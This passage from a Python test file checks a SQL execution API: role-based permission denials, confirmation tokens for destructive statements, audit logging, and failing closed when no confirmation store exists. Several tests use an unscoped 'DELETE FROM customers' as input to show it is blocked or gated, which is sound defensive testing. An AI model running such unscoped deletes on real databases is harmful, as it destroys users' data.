        A caller who can't DELETE at all should get 403 immediately, not a
        token they could never spend.
        """
        reader = make_user(
            roles=[
                make_role(
                    name=f"exec-reader-{uuid.uuid4().hex[:6]}",
                    permission_codes=["execution:select"],
                )
            ]
        )
        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload("DELETE FROM customers"),
            headers=auth_header(reader),
        )
        assert response.status_code == 403

    def test_challenge_and_consume_are_both_audited(
        self, client, exec_auth, exec_connection_id, db_session
    ):
        from app.models.audit_log import AuditLog

        email = f"{uuid.uuid4().hex[:8]}@example.com"
        self._seed_row(client, exec_auth, exec_connection_id, email)

        sql = f"DELETE FROM customers WHERE email = '{email}'"
        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        ).json()["confirmation"]["token"]
        client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql, confirmation_token=token),
            headers=exec_auth,
        )

        events = {row.event_type for row in db_session.query(AuditLog).all()}
        assert "CONFIRMATION_ISSUED" in events
        assert "CONFIRMATION_CONSUMED" in events

    def test_rejected_token_is_audited(self, client, exec_auth, exec_connection_id, db_session):
        from app.models.audit_log import AuditLog

        client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload("DELETE FROM customers", confirmation_token="bogus"),
            headers=exec_auth,
        )
        events = {row.event_type for row in db_session.query(AuditLog).all()}
        assert "CONFIRMATION_REJECTED" in events


class TestConfirmationStoreFailsClosed:
    """A service with no confirmation store must refuse, never bypass."""

    def test_missing_store_refuses_destructive_statement(self):
        from app.runtime.exceptions import ConfirmationTokenError
        from app.services.execution_service import ExecutionService

        connection = MagicMock()
        connection.id = uuid.uuid4()
        connection.dialect.value = "postgresql"
        connection_repo = MagicMock()
        connection_repo.get_by_id.return_value = connection

        service = ExecutionService(
            connection_repository=connection_repo,
            execution_repository=MagicMock(),
            audit_service=MagicMock(),
            table_access_service=MagicMock(),
            confirmation_repository=None,
        )
        request = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="DELETE FROM customers"),
            granted_permissions={"execution:execute"},
        )

        with pytest.raises(ConfirmationTokenError):
            service.execute_sql(uuid.uuid4(), request, current_user=MagicMock())

    def test_missing_store_does_not_block_select(self):
        """SELECT never needs confirmation, so it must not be affected."""
        from app.runtime.models import RawExecutionResult
        from app.services.execution_service import ExecutionService

        connection = MagicMock()
        connection.id = uuid.uuid4()
        connection_repo = MagicMock()
        connection_repo.get_by_id.return_value = connection

        executor = MagicMock()
        executor.execute.return_value = RawExecutionResult(
            columns=["n"], rows=[{"n": 1}], rows_affected=1, execution_time_ms=1.0
        )

        pending_record = MagicMock()
        pending_record.id = uuid.uuid4()
        execution_repo = MagicMock()
        execution_repo.create.return_value = pending_record

        service = ExecutionService(
            connection_repository=connection_repo,
            execution_repository=execution_repo,
            audit_service=MagicMock(),
            table_access_service=MagicMock(),
            confirmation_repository=None,
            executor=executor,
        )
        with patch.object(ExecutionService, "_build_engine", return_value=MagicMock()):
            response = service.execute_sql(
                uuid.uuid4(),
                ExecuteRequest(
                    sql_generation_result=SQLGenerationResult(sql="SELECT 1 AS n"),
                    granted_permissions={"execution:select"},
                ),
                current_user=MagicMock(),
            )
        assert response.status == "executed"


class TestExecutionAPIScopedPermissions:
    def test_select_only_role_can_execute_select_via_raw_endpoint(
        self, client, superuser, make_user, make_role, auth_header, target_db_params
    ):
        conn_id = client.post(
            "/connections",
            json=_real_connection_payload(target_db_params),
            headers=auth_header(superuser),
        ).json()["id"]

        select_only_role = make_role(
            name=f"select-only-{uuid.uuid4().hex[:6]}", permission_codes=["execution:select"]
        )
        select_only_user = make_user(roles=[select_only_role])
        grant_tables(select_only_user, conn_id)

        resp = client.post(
            f"/connections/{conn_id}/execute",
            json={
                "sql_generation_result": {"sql": "SELECT * FROM customers"},
                "granted_permissions": [],  # ignored — server resolves the real set
            },
            headers=auth_header(select_only_user),
        )
        assert resp.status_code == 200
        assert resp.json()["success"] is True

    def test_select_only_role_cannot_insert_via_raw_endpoint(
        self, client, superuser, make_user, make_role, auth_header, target_db_params, db_session
    ):
        conn_id = client.post(
            "/connections",
            json=_real_connection_payload(target_db_params),
            headers=auth_header(superuser),
        ).json()["id"]

        select_only_role = make_role(
            name=f"select-only-{uuid.uuid4().hex[:6]}", permission_codes=["execution:select"]
        )
        select_only_user = make_user(roles=[select_only_role])
        grant_tables(select_only_user, conn_id)

        resp = client.post(
            f"/connections/{conn_id}/execute",
            json={
                "sql_generation_result": {
                    "sql": "INSERT INTO customers (email, name) VALUES ('x@example.com', 'X')"
                },
                "granted_permissions": [],
            },
            headers=auth_header(select_only_user),
        )
        assert resp.status_code == 403
        assert "permission to add data" in resp.json()["detail"]

        from app.models.audit_log import AuditLog

        denied = (
            db_session.query(AuditLog)
            .filter(AuditLog.event_type == "PERMISSION_DENIED")
            .filter(AuditLog.actor_id == select_only_user.id)
            .one()
        )
        assert denied.event_metadata["required_permission"] == "execution:insert"
        assert denied.event_metadata["sql"].startswith("INSERT INTO customers")
